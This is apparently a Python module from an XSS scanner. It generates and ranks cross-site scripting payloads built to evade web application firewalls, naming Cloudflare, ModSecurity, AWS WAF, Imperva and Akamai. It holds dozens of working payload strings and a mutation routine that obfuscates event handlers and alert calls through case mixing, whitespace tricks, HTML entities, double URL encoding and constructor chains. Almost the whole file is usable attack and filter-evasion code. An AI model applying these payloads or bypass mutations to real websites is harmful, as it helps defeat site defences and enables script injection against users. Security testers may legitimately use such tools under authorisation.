"""Aggressive multi-WAF XSS payload mutations and strategy (always-on smart path).

Designed for Cloudflare, ModSecurity, AWS WAF, Imperva, Akamai, Sucuri, and
generic signature filters that return 403 / challenge pages.

Goals:
- Prefer short, high-success vectors that still execute in modern browsers
- Obfuscate signatures WAFs match on (alert, onerror, <script, javascript:)
- Stay correlated with browser confirmation (no noisy external-script payloads)

No extra CLI flags: smart mode applies this by default.
"""

from __future__ import annotations

import functools
import html
import re
import urllib.parse

from .utils import unique_lines

# Core vectors that frequently survive CF / generic managed rulesets
WAF_PRIORITY_PAYLOADS = [
    "<svg/onload=alert(1)>",
    "<img/src=x onerror=alert(1)>",
    "<details/open/ontoggle=alert(1)>",
    "<svg/onload=prompt(8)>",
    "<img/src=x onerror=prompt(8)>",
    "<svg/onload=confirm(1)>",
    "\"><svg/onload=alert(1)>",
    "'><svg/onload=alert(1)>",
    "\"><img/src=x onerror=alert(1)>",
    "'><img/src=x onerror=alert(1)>",
    "\"><details/open/ontoggle=alert(1)>",
    "<img src=x onerror\t=alert(1)>",
    "<img src=x onerror\n=alert(1)>",
    "<svg onload\t=alert(1)>",
    "<img src=x onerror%09=alert(1)>",
    "<img src=x onerror%0a=alert(1)>",
    "<img src=x onerror%0d=alert(1)>",
    "<svg onload%09=alert(1)>",
    "<svg oNlOaD=alert(1)>",
    "<img src=x OnErRoR=alert(1)>",
    "<details open OnToGgLe=alert(1)>",
    "<svg/oNlOaD=alert(1)>",
    "<img/src=x OnErRoR=alert(1)>",
    "\" autofocus onfocus=alert(1) x=\"",
    "' autofocus onfocus=alert(1) x='",
    "\" onfocus=alert(1) autofocus x=\"",
    "' onfocus=alert(1) autofocus x='",
    "<svg><animate onbegin=alert(1) attributeName=x dur=1s>",
    "<svg><set onbegin=alert(1) attributeName=x to=1>",
    "<math><mtext></mtext></math><svg/onload=alert(1)>",
    "<iframe srcdoc=<svg/onload=alert(1)>>",
    "<body/onload=alert(1)>",
    "<marquee/onstart=alert(1)>",
    "<input/onfocus=alert(1) autofocus>",
    "<select/onfocus=alert(1) autofocus>",
    "<textarea/onfocus=alert(1) autofocus>",
    "<video><source onerror=alert(1)>",
    "<audio src=x onerror=alert(1)>",
    "</script><svg/onload=alert(1)>",
    "';</script><svg/onload=alert(1)>",
    "\";</script><svg/onload=alert(1)>",
    "</script><img/src=x onerror=alert(1)>",
    "';alert(1)//",
    "\";alert(1)//",
    "-alert(1)-",
    "'-alert(1)-'",
    "\"-alert(1)-\"",
    "<svg/onload=alert`1`>",
    "<svg/onload=prompt`8`>",
    "<img/src=x onerror=alert`1`>",
    "<svg/onload=top['alert'](1)>",
    "<svg/onload=window['alert'](1)>",
    "<img/src=x onerror=window['alert'](1)>",
    "<svg/onload=(alert)(1)>",
]

HARD_BLOCK_BYPASS_PAYLOADS = [
    "<img src=x onerror=&#97;lert(1)>",
    "<svg onload=&#x61;lert(1)>",
    "<svg onload=/**/alert(1)>",
    "<img src=x onerror=/**/alert(1)>",
    "%3Csvg%2Fonload%3Dalert(1)%3E",
    "%253Csvg%252Fonload%253Dalert(1)%253E",
    "<svg><foreignObject><body xmlns=http://www.w3.org/1999/xhtml onload=alert(1)>",
    "<details open ontoggle=alert(1)><summary>x</summary></details>",
    "\"><button formaction=javascript:alert(1)>x</button>",
    "<math href=javascript:alert(1)>x",
    "<img src=x: onerror=alert(1)>",
    "<img src='x' onerror='alert(1)'>",
    "<svg/onload=globalThis['alert'](1)>",
    "<img/src/onerror=alert(1)>",
    "<svg/onload=alert(String.fromCharCode(49))>",
]

CLOUDFLARE_PRIORITY_PAYLOADS = WAF_PRIORITY_PAYLOADS

WAF_FORCED_POSITIONS = [
    (1, "<svg/onload=alert(1)>"),
    (2, "<img/src=x onerror=alert(1)>"),
    (3, "\"><svg/onload=alert(1)>"),
    (4, "'><svg/onload=alert(1)>"),
    (5, "<details/open/ontoggle=alert(1)>"),
    (6, "<svg oNlOaD=alert(1)>"),
    (7, "<img src=x onerror%09=alert(1)>"),
    (8, "</script><svg/onload=alert(1)>"),
    (9, "\" autofocus onfocus=alert(1) x=\""),
    (10, "<svg><animate onbegin=alert(1) attributeName=x dur=1s>"),
    (11, "<svg/onload=window['alert'](1)>"),
    (12, "<img/src=x onerror=prompt(8)>"),
]

WAF_BLOCK_STATUSES = {401, 403, 406, 419, 429, 503}


def is_cloudflare_signal(waf_signals: list[str] | None) -> bool:
    if not waf_signals:
        return False
    blob = " ".join(waf_signals).lower()
    return any(tok in blob for tok in ("cloudflare", "cf-ray", "cf-cache", "cf-mitigated", "challenge-platform"))


def is_waf_present(waf_signals: list[str] | None) -> bool:
    return bool(waf_signals)


def is_hard_block_signal(waf_signals: list[str] | None) -> bool:
    if not waf_signals:
        return False
    blob = " ".join(waf_signals).lower()
    return any(
        tok in blob
        for tok in (
            "403", "406", "429", "503", "blocking-like", "blocked",
            "challenge", "access denied", "body contains blocking",
        )
    )


@functools.lru_cache(maxsize=12288)
def _waf_mutations_cached(payload: str, aggressive: bool = True) -> tuple[str, ...]:
    decoded = html.unescape(urllib.parse.unquote_plus(payload))
    variants: list[str] = [payload]
    if decoded != payload:
        variants.append(decoded)
    lower = decoded.lower()

    if decoded.startswith("<") and " " in decoded[:48]:
        variants.append(re.sub(r"^<([a-z0-9]+)\s+", r"<\1/", decoded, count=1, flags=re.I))
        variants.append(decoded.replace(" ", "/", 1))

    for event in (
        "onload", "onerror", "onfocus", "ontoggle", "onbegin", "onstart",
        "onclick", "onmouseover", "onpointerover", "onanimationstart",
    ):
        if event not in lower:
            continue
        pattern = re.compile(re.escape(event) + r"\s*=", re.I)
        for sep in ("\t=", "\n=", "%09=", "%0a=", "%0d=", "/**/=", " ="):
            variants.append(pattern.sub(lambda m, s=sep: re.sub(r"=", s, m.group(0), count=1), decoded, count=1))
        mixed = event[:2] + event[2:].upper()
        variants.append(re.sub(event, mixed, decoded, count=1, flags=re.I))
        weird = "".join(c.upper() if i % 2 else c.lower() for i, c in enumerate(event))
        variants.append(re.sub(event, weird, decoded, count=1, flags=re.I))

    if re.search(r"\balert\s*\(", decoded, re.I) or "alert(1)" in decoded:
        for repl in (
            "confirm(1)", "prompt(8)", "prompt`8`", "alert`1`", "(alert)(1)",
            "top['alert'](1)", "window['alert'](1)", "self['alert'](1)",
            "parent['alert'](1)", "globalThis['alert'](1)",
            "[].constructor.constructor('alert(1)')()",
        ):
            variants.append(re.sub(r"alert\s*\(\s*1\s*\)", repl, decoded, count=1, flags=re.I))
            variants.append(decoded.replace("alert(1)", repl))

    if re.search(r"\bon[a-z]+\s*=", decoded, re.I):
        variants.append(re.sub(r"(?i)(on[a-z]+)\s*=", r"\1=<!--x-->", decoded, count=1))
        variants.append(re.sub(r"(?i)(on[a-z]+)\s*=", r"\1/**/=", decoded, count=1))

    if any(ch in decoded for ch in "<>\"'"):
        variants.append(urllib.parse.quote(decoded, safe=""))
        variants.append(urllib.parse.quote_plus(decoded, safe=""))
        selective = (
            decoded.replace("<", "%3C").replace(">", "%3E")
            .replace('"', "%22").replace("'", "%27")
        )
        if selective != decoded:
            variants.append(selective)
        variants.append(decoded.replace(" ", "%20"))
        variants.append(decoded.replace(" ", "+"))
        if aggressive:
            variants.append(decoded.replace("<", "%253C").replace(">", "%253E"))
            variants.append(urllib.parse.quote(urllib.parse.quote(decoded, safe=""), safe=""))

    if "alert" in lower and aggressive:
        variants.append(re.sub(r"(?i)alert", "&#97;lert", decoded, count=1))
        variants.append(re.sub(r"(?i)alert", "&#x61;lert", decoded, count=1))

    if decoded.startswith("<") and not decoded.startswith(('"', "'", "`")):
        variants.extend([f'">{decoded}', f"'>{decoded}", f"`>{decoded}"])

    if re.search(r"\bon[a-z]+\s*=", decoded, re.I) and not decoded.startswith(('"', "'")):
        variants.extend([f'"{decoded}', f"'{decoded}"])

    if decoded.startswith(("<svg", "<img", "<details")):
        variants.append(f"<math>{decoded}</math>")

    return tuple(unique_lines(v for v in variants if v and 2 <= len(v) <= 520))


def waf_mutations(payload: str, aggressive: bool = True) -> list[str]:
    return list(_waf_mutations_cached(payload, aggressive))


def expand_with_waf_bypass(
    payloads: list[str],
    waf_signals: list[str] | None,
    smart: bool = True,
    *,
    always: bool = False,
) -> list[str]:
    base = list(payloads)
    expanded: list[str] = []
    apply_full = is_waf_present(waf_signals) or always
    if not apply_full:
        return base

    if is_hard_block_signal(waf_signals) or is_cloudflare_signal(waf_signals):
        expanded.extend(WAF_PRIORITY_PAYLOADS)
        expanded.extend(HARD_BLOCK_BYPASS_PAYLOADS)
    elif is_waf_present(waf_signals):
        expanded.extend(WAF_PRIORITY_PAYLOADS)
    else:
        expanded.extend(WAF_PRIORITY_PAYLOADS[:18])

    for payload in base:
        expanded.append(payload)
        if smart:
            aggressive = bool(waf_signals)
            expanded.extend(waf_mutations(payload, aggressive=aggressive or always))

    return unique_lines(expanded)


def order_payloads_for_waf(
    payloads: list[str],
    contexts: set[str],
    waf_signals: list[str] | None,
    score_fn,
) -> list[str]:
    scored = [(score_fn(payload, contexts), index, payload) for index, payload in enumerate(payloads)]
    scored.sort(key=lambda item: (-item[0], item[1]))
    ordered = [payload for _, _, payload in scored]

    if is_cloudflare_signal(waf_signals) or is_hard_block_signal(waf_signals):
        forced = WAF_FORCED_POSITIONS
    elif is_waf_present(waf_signals):
        forced = WAF_FORCED_POSITIONS[:8]
    else:
        forced = WAF_FORCED_POSITIONS[:6]

    for position, payload in forced:
        ordered = [item for item in ordered if item != payload]
        ordered.insert(max(0, position - 1), payload)

    if is_cloudflare_signal(waf_signals) or is_hard_block_signal(waf_signals):
        for payload in reversed(WAF_PRIORITY_PAYLOADS[:20]):
            if payload in ordered:
                ordered = [item for item in ordered if item != payload]
                ordered.insert(0, payload)

    return ordered


def waf_strategy_notes(waf_signals: list[str] | None) -> list[str]:
    if not waf_signals:
        return [
            "Smart path active: high-signal and common bypass shapes are prioritized by default.",
        ]
    notes = [
        "WAF signals present: aggressive bypass mutations enabled "
        "(slash tags, whitespace event separators, case mixing, encoding layers, confirm/prompt).",
    ]
    if is_cloudflare_signal(waf_signals):
        notes.append(
            "Cloudflare fingerprint detected: prioritizing CF-oriented short vectors "
            "and hard-block evasion set."
        )
    if is_hard_block_signal(waf_signals):
        notes.append(
            "Blocking-class responses (403/challenge-like) observed: expanded hard-block "
            "bypass set is in play."
        )
    notes.append(
        "Prefer browser confirmation on candidates; reflection alone under WAF is not treated as confirmed."
    )
    return notes


def should_treat_status_as_waf_block(http_status: int | None) -> bool:
    return http_status in WAF_BLOCK_STATUSES
